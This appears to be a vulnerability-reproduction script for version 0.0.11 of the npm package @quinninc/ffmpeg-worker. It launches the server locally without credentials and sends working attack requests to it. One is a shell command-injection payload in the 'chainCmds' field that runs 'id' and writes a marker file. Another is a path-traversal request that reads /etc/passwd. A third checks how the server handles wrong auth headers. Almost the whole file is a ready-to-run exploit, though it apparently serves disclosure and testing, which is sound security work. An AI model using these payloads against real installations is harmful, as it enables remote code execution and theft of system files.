import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { networkInterfaces, tmpdir } from "node:os";
import { join } from "node:path";

const packageDir = process.env.FFMPEG_WORKER_DIR;
const entry = packageDir ? join(packageDir, "build/index.js") : "";
if (!entry || !existsSync(entry)) {
  console.error("Set FFMPEG_WORKER_DIR to an install containing @quinninc/ffmpeg-worker@0.0.11");
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const lab = mkdtempSync(join(tmpdir(), "ffmpeg-worker-repro-"));
const marker = join(lab, "marker.txt");
const port = 33130;
const env = { ...process.env, PORT: String(port) };
delete env.CLIENT_ID;
delete env.CLIENT_SECRET;
delete env.NODE_ENV;

const server = spawn(process.execPath, [entry], {
  cwd: packageDir,
  env,
  stdio: ["ignore", "pipe", "pipe"],
});

try {
  await new Promise((resolve, reject) => {
    let output = "";
    const deadline = Date.now() + 15000;
    const timer = setInterval(() => {
      if (output.includes(`on port ${port}`)) {
        clearInterval(timer);
        resolve();
      } else if (Date.now() > deadline) {
        clearInterval(timer);
        reject(new Error(`server did not start: ${output}`));
      }
    }, 50);
    server.stdout.on("data", (chunk) => (output += chunk));
    server.stderr.on("data", (chunk) => (output += chunk));
  });

  const url = `http://${hostAddress}:${port}`;
  const processResponse = await fetch(`${url}/api/ffmpeg/process`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chainCmds: [`;id;printf FFMPEG_WORKER_RCE > ${marker};#`],
    }),
  });
  const processBody = await processResponse.text();
  console.log(`listener=${hostAddress}:${port}`);
  console.log(`processStatus=${processResponse.status} processBody=${processBody}`);
  console.log(`marker=${existsSync(marker) ? readFileSync(marker, "utf8") : "ABSENT"}`);

  const traversal = await fetch(`${url}/api/files/read`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ path: "../../../../../../etc/passwd" }),
  });
  const traversalBody = await traversal.text();
  console.log(`traversalStatus=${traversal.status} passwdPrefix=${traversalBody.slice(0, 80)}`);

  const denied = await fetch(`${url}/api/ffmpeg/process`, {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "x-client-id": "wrong",
      "x-client-secret": "wrong",
    },
    body: JSON.stringify({ chainCmds: [";id;#"] }),
  });
  console.log(`wrongHeadersStatus=${denied.status} wrongHeadersBody=${await denied.text()}`);
} finally {
  server.kill("SIGTERM");
  await new Promise((resolve) => {
    const timer = setTimeout(resolve, 2000);
    server.once("exit", () => {
      clearTimeout(timer);
      resolve();
    });
  });
  rmSync(lab, { recursive: true, force: true });
}
